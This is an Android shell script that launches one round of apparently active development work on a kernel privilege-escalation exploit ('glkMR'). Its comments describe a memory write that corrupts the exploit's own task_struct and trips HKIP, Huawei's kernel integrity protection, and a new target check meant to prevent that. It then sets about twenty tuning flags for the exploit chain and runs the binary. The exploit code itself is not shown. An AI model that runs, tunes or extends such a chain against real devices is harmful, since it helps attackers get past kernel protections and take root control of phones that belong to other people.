#!/system/bin/sh
# Round 104: minimal chain + swap-target validation.
# The previous minimal run died silently (no oops, no verdict).  The suspicion is
# that the store hit the *exploit's own* task_struct, so the exploit's next syscall
# was SIGKILLed by HKIP.  GLK_TARGET_CHECK1 reads task->comm first (one chain) and
# refuses the swap when the candidate is not the victim.
export GLK_L5=1
export GLK_HKIP_UNSHARE=1
export GLK_TARGET_CHECK1=1
export GLK_SIGKICK=1
export GLK_SIGGUARD=1
export GLK_NO_PUNCH=1
export GLK_SHIFT=4
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_LOCK_ZEROSLOT=1
export GLK_NO_TIF_FIX=1
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 300 ./glkMR --load-prebuilt-profile ./profile.bin > /data/local/tmp/l5_r111.log 2>&1
echo "rc=$?" > /data/local/tmp/l5_r111.rc
sync
